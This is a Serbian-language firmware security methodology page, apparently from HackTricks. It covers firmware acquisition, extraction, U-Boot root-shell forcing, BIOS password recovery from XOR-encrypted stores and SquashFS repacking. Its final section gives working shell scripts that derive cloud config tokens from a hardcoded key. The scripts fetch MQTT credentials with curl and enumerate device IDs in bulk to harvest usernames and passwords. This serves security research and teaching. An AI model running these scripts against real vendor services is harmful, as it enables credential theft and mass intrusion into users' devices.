# <span class="translation-source-anchor" id="firmware-analysis"></span>Analiza firmvera

{{#include ../../banners/hacktricks-training.md}}

Za korak dešifrovanja firmvera u lancu pristupa DDS/RTPS usluzi, pogledajte [složeni pivot Unitree UPK](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access).

## <span class="translation-source-anchor" id="introduction"></span>**Uvod**

### <span class="translation-source-anchor" id="related-resources"></span>Povezani resursi

Za preuzimanje firmvera preko izloženih hardverskih interfejsa, pogledajte [preuzimanje firmvera preko UART konzole](../hardware-hacking/uart.md#dumping-firmware-with-uart-console) i [preuzimanje sadržaja SPI fleš memorije](../hardware-hacking/spi.md#dumping-firmware-from-eeproms). Za ponovljivo snimanje UART izlaza tokom pokretanja, pre pristupa konzoli, pogledajte [napajanje i akviziciju osciloskopom kontrolisane pomoću SCPI-ja](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi).

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

Firmware je ključni softver koji omogućava ispravan rad uređaja tako što upravlja komunikacijom između hardverskih komponenti i softvera sa kojim korisnici stupaju u interakciju i omogućava je. Čuva se u trajnoj memoriji, što uređaju omogućava da pristupa važnim instrukcijama od trenutka kada se uključi, čime se pokreće operativni sistem. Ispitivanje firmvera i njegove potencijalne izmene predstavljaju ključan korak u otkrivanju bezbednosnih ranjivosti.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**Prikupljanje informacija**

**Prikupljanje informacija** je ključan prvi korak u razumevanju sastava uređaja i tehnologija koje koristi. Ovaj proces podrazumeva prikupljanje podataka o:

- Arhitekturi procesora i operativnom sistemu koji koristi
- Specifičnostima pokretačkog programa
- Hardverskom rasporedu i tehničkoj dokumentaciji
- Metrikama baze koda i lokacijama izvornog koda
- Spoljnim bibliotekama i vrstama licenci
- Istoriji ažuriranja i regulatornim sertifikatima
- Dijagramima arhitekture i toka
- Bezbednosnim procenama i utvrđenim ranjivostima

U tu svrhu, alati za **obaveštajne podatke iz otvorenih izvora (OSINT)** neprocenjivi su, kao i analiza svih dostupnih softverskih komponenti otvorenog koda putem ručnih i automatizovanih procesa pregleda. Alati kao što su [Coverity Scan](https://scan.coverity.com) i [LGTM kompanije Semmle](https://lgtm.com/#explore) nude besplatnu statičku analizu koja se može iskoristiti za pronalaženje potencijalnih problema.

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**Pribavljanje firmvera**

Firmver se može pribaviti na različite načine, od kojih svaki ima svoj nivo složenosti:

- **Direktno** od izvora (programera, proizvođača)
- **Izgradnjom** prema priloženim uputstvima
- **Preuzimanje** sa zvaničnih sajtova za podršku
- Korišćenje upita **Google dork** za pronalaženje hostovanih datoteka firmvera
- Direktan pristup **skladištu u oblaku** , pomoću alata kao što je [S3Scanner](https://github.com/sa7mon/S3Scanner)
- Presretanje **ažuriranja** pomoću napada posrednika (man-in-the-middle)
- **Izdvajanje** sa uređaja putem veza kao što su **UART**, [**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash) ili **PICit**
- **Prisluškivanje** zahteva za ažuriranje u komunikaciji uređaja
- Pronalaženje i korišćenje **hardkodiranih krajnjih tačaka za ažuriranje**
- **Izvlačenje** iz pokretačkog programa ili mreže
- **Uklanjanje i očitavanje** memorijskog čipa, kada ništa drugo ne uspe, pomoću odgovarajućih hardverskih alata

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>Samo UART dnevnici: prinudno pokretanje root ljuske preko U-Boot okruženja u fleš memoriji

Ako se UART RX ignoriše (služi samo za dnevnike), i dalje možete prinudno pokrenuti init ljusku tako što ćete **izmeniti U-Boot blob okruženja** van uređaja:<sup>[[6]](#references)</sup>

1. Očitati SPI fleš memoriju pomoću SOIC-8 kopče i programatora (3,3 V):
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. Pronaći particiju U-Boot okruženja, izmeniti `bootargs` tako da uključuje `init=/bin/sh` i **ponovo izračunati U-Boot env CRC32** za blob.
3. Ponovo upisati samo particiju okruženja i restartovati uređaj; na UART-u bi trebalo da se pojavi ljuska.

Ovo je korisno kod ugrađenih uređaja kod kojih je ljuska pokretačkog programa onemogućena, ali je particija okruženja upisiva putem spoljnog pristupa fleš memoriji.

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>Otkrivanje zaštićenog koda putem zadatka kopiranja u zaštitnom zidu

Neki MCU-ovi omogućavaju nezaštićenom aplikacionom kodu da pozove prolaz ka zaštićenoj oblasti, umesto da direktno čita zaštićenu fleš memoriju. Nakon što se obezbedi izvršavanje aplikacionog koda, pregledajte svaki zadatak prolaza kao zaseban primitiv za prenos memorije. U slučaju uređaja Cypherock X1, STM32L4 prolaz kroz zaštitni zid prihvatao je zadatak, spoljašnji pokazivač na `data`, dužinu i zaštićenu `address`. Zadatak upisivanja nije odbacio izvorni pokazivač `data` koji je upućivao u kod zaštitnog zida. Pozivalac nije mogao direktno da čita taj kod, ali je sam prolaz mogao da ga kopira u zaštićeno nepromenljivo skladište koje je dozvoljeni zadatak čitanja mogao da izloži.<sup>[[15]](#references)</sup>

Da biste ponovili ovu vrstu otkrivanja, pronađite upisivu stranicu zaštićenog skladišta sa odgovarajućim zadatkom čitanja, postavite izvor upisa na uzastopne adrese zaštićenog koda, a zatim pročitajte privremeno sačuvane bajtove. Pre ponavljanja upisa proverite medijum za skladištenje: u ovom slučaju radilo se o fleš memoriji, pa je stranicu trebalo obrisati pre ponovne upotrebe. Istraživači su koristili rutinu koja je obrisala i vratila važeći sadržaj bezbednog skladišta podataka, a zatim privremeno smestila kod u preostali slobodan prostor, umesto da prepiše podatke novčanika. За ово је потребно извршавање кода на MCU-у и доступна капија за позиве; ово није заобилажење директног читања са неаутентификованог хоста.<sup>[[15]](#references)</sup>

Повраћени код може открити [пропусте у поверењу при ажурирању фирмвера и провери интегритета покретања](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>Анализа фирмвера

Сада када **имате фирмвер**, потребно је да издвојите информације о њему како бисте знали како да поступите. За то можете да користите разне алате:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

Ако помоћу тих алата не пронађете много тога, проверите **ентропију** слике помоћу `binwalk -E <bin>`. Ако је ентропија ниска, вероватно није шифрована. Ако је висока, вероватно је шифрована (или компресована на неки начин).

Поред тога, помоћу ових алата можете да издвојите **датотеке уграђене у фирмвер**:


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

Или користите [**binvis.io**](https://binvis.io/#/) ([код](https://code.google.com/archive/p/binvis/)) да прегледате датотеку.

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>Сирови графички ресурси на спољној флеш меморији

Спољни SPI дамп није нужно извршни фирмвер MCU-а. За Cortex-M уређај упоредите почетак сваког потенцијалног региона кода са мапом меморије уређаја: уобичајена табела вектора почиње вероватном вредношћу показивача стека у SRAM-у и адресом обрађивача ресетовања у извршној меморији. Само одсуство табеле вектора на померају нула не доказује да цео чип нема код; прегледајте и друге помераје и распоред покретања. Ако `binwalk` не пронађе контејнер, прегледајте сирове бајтове и повежите адресе читања флеш меморије из [декодиране SPI анализе](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer) са радњама које учитавају нове екране.<sup>[[14]](#references)</sup>

Код региона са графичким ресурсима за екран испробајте различите формате пиксела и димензије, уместо да претпоставите да је реч о PNG/JPEG формату. На наведеном уређају коришћени су **кадрови резолуције 80×160 у формату RGB565, са малим редоследом бајтова** : при два бајта по пикселу, кадар заузима **25.600 бајтова** (25 KiB), а не 24 килобита. Декодирана адреса читања флеш меморије открила је померај ресурса екрана; истраживач је конвертовао припремљену слику помоћу `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb`, заменио ресурс исте величине у оригиналном дампу, уписао га помоћу `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin` и потврдио да се нова слика приказује на екрану. Ово показује да су *спољни графички ресурси екрана* уписиви, а не да је извршено издвајање или поновно флешовање интерног фирмвера MCU-а. Сачувајте оригинални дамп и проверите димензије, редослед бајтова, померај и дужину замене пре уписивања.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>Диференцијална анализа флеш меморије и складишта XOR тајни које се могу повратити

Када формат складиштења поставке фирмвера није документован, прво обавите неколико подударних читања флеш меморије, промените **тачно једну** поставку, поново направите дамп целог чипа и упоредите помераје. Понављање експеримента са контролисаним вредностима разликује поставку од бројача и метаподатака уписа; промене на новим померајима, уместо на постојећим, указују на складиште које прихвата само додавање или је организовано као дневник. Задржите и обрисане/поништене ставке јер њихови подаци можда и даље могу да се поврате.<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

Када пронађете регион, издвојите модуле фирмвера помоћу алата као што је `binwalk` и обрнутим инжењерингом у Ghidra-и анализирајте функције за упис и валидацију. Потврдите границе поља, допуњавање, индексирање кључева и извођење кључева у коду, уместо да шему закључујете само на основу образаца шифрованог текста.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>Повраћај кључева из шифрованог нултог допуњавања

Као што је описано у одељку [Шифровање засновано на XOR-у](../../crypto/symmetric/#xor-based-encryption), познати отворени текст открива бајтове тока кључа на истим померајима. Поље фиксне величине је посебно изложено када се допуна нулама протеже преко свих индекса кључа који се понавља: шифрована допуна директно открива те бајтове кључа јер `0x00 XOR key_byte = key_byte`. Ако су покривени сви индекси кључа, реконструишите кључ из завршног дела шифртекста и дешифрујте попуњене бајтове.<sup>[[12]](#references)</sup>

Dell-ов рањиви формат DVAR лозинке за BIOS је конкретан пример: бајт `0` поља од 32 бајта је у отвореном тексту, док се за бајтове `1..31` користи кључ који се понавља од 20 бајтова.<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

За лозинку дужине `L`, позиције `L..31` биле су нуле пре XOR операције. Када `L <= 12`, те позиције покривају сваки индекс кључа, па се цео кључ и лозинка могу повратити без исцрпне претраге:<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>Издвајање кључева из историјских записа

Немојте анализирати сваки запис засебно. DVAR кључ се изводи приближно као `modified_md5(device_seed || variable_GUID || password[0])`: семе уређаја и GUID су фиксни, а једини улаз који зависи од лозинке јесте први бајт у отвореном тексту. То даје највише 256 кључева по уређају, а записи који почињу истим бајтом деле исти кључ. Групишите активне и обрисане записе према том бајту; кратак историјски запис може да открије цео кључ преко допуне и дешифрује тренутни, дужи запис чија допуна сама по себи није довољна. Зато промена лозинке може повећати изложеност ако се стари шифртекст означи као обрисан, уместо да се избрише.<sup>[[12]](#references)</sup>

Алат [`dellpwn`](https://github.com/R3n5k1/dellpwn) проналази DVAR, проверава кандидате за записе, враћа лозинке и може да прикаже сирове сачуване бајтове и бајтове кључа. Направите га из клонираног складишта и скенирајте проверену флеш слику на следећи начин:<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

За прилагођене парсере, одбацујте лажно позитивне резултате на основу структуре записа, ограничења за штампарске знакове, провера допуне нулама, ентропије кључа и доследности на местима где се кључ понавља. Ако поновљени дампови показују ретке промене појединачних битова при сваком упису, набројте уочене маске и рангирајте исправке помоћу ових ограничења, али нејасне знакове прикажите као двосмислене уместо да хеуристички резултат представљате као тачно враћену вредност.<sup>[[12]](#references)</sup>

Верификатори лозинки треба да чувају сољену, итеративну једносмерну хеш-вредност, а не реверзибилни шифртекст, док складишта са структуром дневника треба безбедно да уклањају застарели тајни материјал.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>Преузимање система датотека

Помоћу претходно наведених алата са коментарима, као што је `binwalk -ev <bin>`, требало би да сте могли да **издвојите систем датотека**.\
Binwalk га обично издваја унутар **директоријума чији је назив тип система датотека**, а то је обично један од следећих типова: squashfs, ubifs, romfs, rootfs, jffs2, yaffs2, cramfs, initramfs.

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>Ручно издвајање система датотека

Понекад binwalk **нема магични бајт система датотека у својим потписима**. У тим случајевима употребите binwalk да **пронађете померај система датотека и издвојите компресовани систем датотека** из бинарне датотеке, а затим **га ручно распакујте** у складу са његовим типом, пратећи доленаведене кораке.

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

Покрените следећу **наредбу dd** да бисте издвојили Squashfs систем датотека.

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

Уместо тога, може се покренути и следећа наредба.

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- За squashfs (коришћен у горњем примеру)

`$ unsquashfs dir.squashfs`

Датотеке ће се затим налазити у директоријуму „`squashfs-root`“.

- CPIO архивске датотеке

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- За системе датотека jffs2

`$ jefferson rootfsfile.jffs2`

- Za UBIFS sisteme datoteka sa NAND fleš memorijom

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>Ponovno pakovanje SquashFS rootfs-a unutar sirove fleš slike

Da biste izmenili SquashFS korenski sistem datoteka u sirovom fleš dump-u, pronađite početak i veličinu particije u tabeli particija ciljnog uređaja, a zatim izdvojite samo tu oblast. U dokumentovanom dump-u Contra Pocket Player-a od 128 MiB, rootfs počinje na LBA 32768 i zauzima 133120 sektora od 512 bajtova (65 MiB). Ponovo ga napravite koristeći originalnu gzip kompresiju i veličinu bloka od 131072 bajta. Proverite da li rezultat staje u particiju pre nego što ga upišete u kopiju celog dump-a. Završni RockUSB upis zavisi od konkretnog uređaja; ovaj postupak ne zaobilazi provere potpisa firmvera na drugim uređajima.<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

Za izdvajanje i ponovno pakovanje koristite sistem datoteka koji razlikuje velika i mala slova. Ovaj rootfs sadrži simboličke veze i `libMali.so` i `libmali.so`. Na macOS volumenu koji ne razlikuje velika i mala slova, `unsquashfs` ne može da napravi obe; nedostajuća veza može da spreči pokretanje RetroArch-a nakon ponovnog flešovanja. Proverite da li su obe veze sačuvane nakon izdvajanja, pre nego što ponovo napravite sliku.<sup>[[20]](#references)</sup>

Za tumačenje tabele particija pogledajte [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table). Za kontekst provere potpisa pogledajte [Integritet firmvera](firmware-integrity.md).

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>Rekonstrukcija podeljenih ugrađenih korenskih sistema datoteka

Ako sirovi eMMC/SSD dump sadrži ispravno zaglavlje sistema datoteka, ali se njegovi pomeraji metapodataka protežu izvan nominalne particije, nemojte ga odmah proglasiti oštećenim. Ugrađeni kod za pokretanje može da sastavi stvarni korenski uređaj iz više fizičkih opsega pomoću Device Mapper-a, pa izdvajanje jedne GPT particije daje samo prvi segment.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>Početna trijaža celokupne slike medijuma

Najpre proverite da je pribavljanje završeno, da je veličina stabilna i da nijedan proces još ne drži sliku otvorenom za pisanje. Ako naziv datoteke sadrži početnu/završnu adresu, uporedite taj opseg sa stvarnim brojem bajtova. Oporavite GPT u režimu samo za čitanje i prikačite samo potreban opseg; **nemojte** pokretati `vgchange -ay` nad nepouzdanim fizičkim volumenom na radnoj stanici, jer može doći do sukoba grupa volumena i nenamernih upisa.<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

Prednost dajte privremenoj VM mašini kada originalna logika inicijalizacije ili LVM stog mora da pristupi celoj slici. Istorijski zapisi pokretanja sa standardne particije za pokretanje naročito su korisni: pokretački program možda je zabeležio pomeraje vlasničkog kontejnera, dužine komponenti, izbor slota, pravila poravnanja i proveru potpisa. Pomoću tih vrednosti izdvojite ugrađeni komandni red/kernel/initramfs, a zatim nezavisno proverite svaki izlaz pomoću `file`, bajtova magične vrednosti i `binwalk`; čitanje do kraja kontejnera može slučajno da doda initrd, ACPI objekat, ili potpis kernelu.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>Oporavite blokovsko mapiranje pri pokretanju

Izdvojite initramfs kernela i izvršite reverzno inženjerstvo njegovog `/init`, kao i svih biblioteka za skladištenje. U odeljku [Alati za reverzno inženjerstvo i osnovne metode](../../reversing/reversing-tools-basic-methods/) pratite reference ka stringovima `/proc/cmdline`, `/dev/mapper/`, `dmsetup`, `BLKGETSIZE64` i putanjama particija; zatim pratite kod koji bira aktivni A/B slot i sastavlja tabelu. Korisne početne tačke u radare2 su `r2 -A init`, `afl`, `pdf @ main` i `pdf @ fcn.xxxxx`.<sup>[[9]](#references)</sup>

Cilj linear mapira uzastopne opsege virtuelnog uređaja na opsege jednog ili više pozadinskih uređaja. Oporavljena tabela sa dva segmenta obično ima sledeći oblik (sve pozicije i dužine izražene su u sektorima od 512 bajtova):<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

Tačno reprodukujte aritmetiku mašinskog koda, uključujući širinu celih brojeva, pomeranja bitova i konverzije jedinica. Na primer, sledeći izraz zaokružuje veličinu u bajtovima naniže na granicu od 4 KiB, pa je tek onda pretvara u sektore od 512 bajtova; zamena izrazom `p4_bytes // 512` pomera izabrani završni opseg za `p4_bytes % 4096` kad god particija nije poravnata na granicu stranice.<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

Rekonstruišite ravnu sliku za analizu tako što ćete kopirati opsege redosledom iz tabele, u ograničenim blokovima, umesto da učitavate ceo dump medijuma u memoriju. Time se izbegava i kreiranje maperskih uređaja na hostu. GPT pomeraje, obrnute brojeve sektora i rezultujuću dužinu izlaza proveravajte kao zasebne tvrdnje.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>Razlikovanje oštećenja od stalne greške u rekonstrukciji

Za SquashFS proverite magičnu vrednost `hsqs` i dekodirajte 64-bitno polje `bytes_used` u little-endian formatu na pomeraju 40 superbloka pre pokretanja komande `unsquashfs`. Ako izdvajanje ne uspeva u više nepovezanih struktura, pretražite širok opseg oko očekivanih pozicija i zahtevajte uverljive strukturne kandidate: dekompresibilan blok metapodataka, nekoliko uzastopnih ispravnih unosa direktorijuma, uverljiva polja inode-a, korenski inode usklađen sa brojem inode-a ili ispravnu strukturu metapodataka za proveru integriteta. Jedan magični bajt nije dovoljan.<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

Kada isti potpisani pomak čini validnim nezavisne strukture — na primer, metapodatke direktorijuma i verity zapis — verovatni uzrok je sistematska greška u početku segmenta, a ne nedostajući bajtovi. Vratite se na obrnutu aritmetiku i potražite odbačene ostatke pri deljenju, predznak, prekoračenje ili zaokruživanje na sektor/stranicu pre pokušaja oporavka izgubljenih podataka ili zakrpljivanja metapodataka sistema datoteka.<sup>[[9]](#references)</sup>

Na kraju, držite granice zaštite odvojeno: LUKS volumeni zaštićeni ključem TPM-a štite poverljivost podataka, dok potpisano dm-verity mapiranje štiti integritet korenskog sistema datoteka. Softverski TPM ne može da povrati ključ zapečaćen za originalni fizički TPM, a pokretanje izmenjenog SquashFS-a pomoću istraživačkog init-a koji izostavlja proveru verity-ja ne falsifikuje njegov potpis niti zaobilazi dm-verity.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>Analiza firmvera

Kada se firmver pribavi, neophodno je analizirati ga da bi se razumela njegova struktura i potencijalne ranjivosti. Ovaj postupak podrazumeva korišćenje različitih alata za analizu i izdvajanje korisnih podataka iz slike firmvera.

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>Alati za početnu analizu

Dodatne alate i literaturu za analizu firmvera potražite u [odeljku o firmveru u delu „Alati i resursi trećih strana”](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware).

Dostupan je skup komandi za početni pregled binarne datoteke (u daljem tekstu `<bin>`). Ove komande pomažu u prepoznavanju tipova datoteka, izdvajanju nizova, analizi binarnih podataka i razumevanju detalja o particijama i sistemu datoteka:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

Da bi se procenilo da li je slika šifrovana, pomoću `binwalk -E <bin>` proverava se **entropija** . Niska entropija ukazuje na odsustvo šifrovanja, dok visoka entropija ukazuje na moguće šifrovanje ili kompresiju.

Za izdvajanje **ugrađenih datoteka** preporučuju se alati i resursi kao što su dokumentacija **file-data-carving-recovery-tools** i **binvis.io** za pregled datoteka.

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>Izdvajanje sistema datoteka

Pomoću `binwalk -ev <bin>` obično se može izdvojiti sistem datoteka, često u direktorijum nazvan prema tipu sistema datoteka (npr. squashfs, ubifs). Međutim, kada **binwalk** ne prepozna tip sistema datoteka zbog nedostajućih magičnih bajtova, neophodno je ručno izdvajanje. To podrazumeva korišćenje komande `binwalk` za pronalaženje pomaka sistema datoteka, a zatim komande `dd` za izdvajanje sistema datoteka:

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

Nakon toga se, u zavisnosti od tipa sistema datoteka (npr. squashfs, cpio, jffs2, ubifs), koriste različite komande za ručno izdvajanje sadržaja.

### <span class="translation-source-anchor" id="filesystem-analysis"></span>Analiza sistema datoteka

Kada se sistem datoteka izdvoji, počinje potraga za bezbednosnim propustima. Posebna pažnja posvećuje se nebezbednim mrežnim demonima, unapred definisanim akreditivima, API krajnjim tačkama, funkcijama servera za ažuriranje, nekompajliranom kodu, skriptama za pokretanje i kompajliranim binarnim datotekama za analizu van mreže.

**Ključne lokacije** i **stavke** koje treba pregledati obuhvataju:

- **etc/shadow** i **etc/passwd** za akreditive korisnika
- SSL sertifikate i ključeve u direktorijumu **etc/ssl**
- Konfiguracione datoteke i skripte zbog mogućih ranjivosti
- Ugrađene binarne datoteke za dalju analizu
- Uobičajeni veb-serveri i binarne datoteke IoT uređaja

Nekoliko alata pomaže u otkrivanju osetljivih informacija i ranjivosti u okviru sistema datoteka:

- [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) i [**Firmwalker**](https://github.com/craigz28/firmwalker) za pretragu osetljivih informacija
- [**Firmware Analysis and Comparison Tool (FACT)**](https://github.com/fkie-cad/FACT_core) za sveobuhvatnu analizu firmvera
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer), [**ByteSweep**](https://gitlab.com/bytesweep/bytesweep), [**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go), i [**EMBA**](https://github.com/e-m-b-a/emba) za statičku i dinamičku analizu

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>Bezbednosne provere kompajliranih binarnih datoteka

Izvorni kôd i kompajlirane binarne datoteke pronađene u sistemu datoteka treba proveriti da bi se otkrile ranjivosti. Alati kao što su **checksec.sh** za Unix binarne datoteke i **PESecurity** za Windows binarne datoteke pomažu u identifikovanju nezaštićenih binarnih datoteka koje bi mogle biti zloupotrebljene.

## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>Prikupljanje konfiguracije iz oblaka i MQTT akreditiva pomoću tokena izvedenih iz URL-a

Mnogi IoT čvorišni uređaji preuzimaju konfiguraciju za svaki uređaj sa krajnje tačke u oblaku koja izgleda ovako:<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

Tokom analize firmvera možete otkriti da se `<token>` lokalno izvodi iz ID-ja uređaja pomoću ugrađene tajne, na primer:

- token = MD5( deviceId || STATIC_KEY ) i predstavljen je kao heksadecimalni zapis velikim slovima

Ovaj dizajn omogućava svakome ko sazna deviceId i STATIC_KEY da ponovo sastavi URL i preuzme konfiguraciju iz oblaka, čime se često otkrivaju MQTT akreditivi u otvorenom tekstu i prefiksi tema.

Практични ток рада:

1) Izdvojite deviceId iz UART zapisa pokretanja

- Povežite UART adapter od 3,3 V (TX/RX/GND) i snimite zapise:

```bash
picocom -b 115200 /dev/ttyUSB0
```

- Potražite redove koji prikazuju obrazac URL-a konfiguracije iz oblaka i adresu brokera, na primer:

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) Otkrijte STATIC_KEY i algoritam tokena iz firmvera

- Učitajte binarne datoteke u Ghidra/radare2 i potražite putanju konfiguracije ("/pf/") ili upotrebu MD5.
- Potvrdite algoritam (npr. MD5(deviceId||STATIC_KEY)).
- Izvedite token u Bash-u i pretvorite sažetak u velika slova:

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) Prikupite konfiguraciju iz oblaka i MQTT akreditive

- Sastavite URL i preuzmite JSON pomoću curl-a; raščlanite ga pomoću jq da biste izdvojili tajne:

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) Zloupotrebite MQTT u otvorenom tekstu i slabe ACL-ove za teme (ako postoje)

- Koristite pribavljene akreditive da biste se pretplatili na teme održavanja i potražili osetljive događaje:

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) Nabrajanje predvidljivih ID-jeva uređaja (u velikom obimu, uz ovlašćenje)

- Mnogi ekosistemi sadrže bajtove OUI-ja proizvođača, proizvoda ili tipa, praćene sekvencijalnim sufiksom.
- Možete programski isprobavati kandidate za ID-jeve, izvoditi tokene i preuzimati konfiguracije:

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

Napomene
- Uvek pribavite izričito ovlašćenje pre pokušaja masovnog nabrajanja.
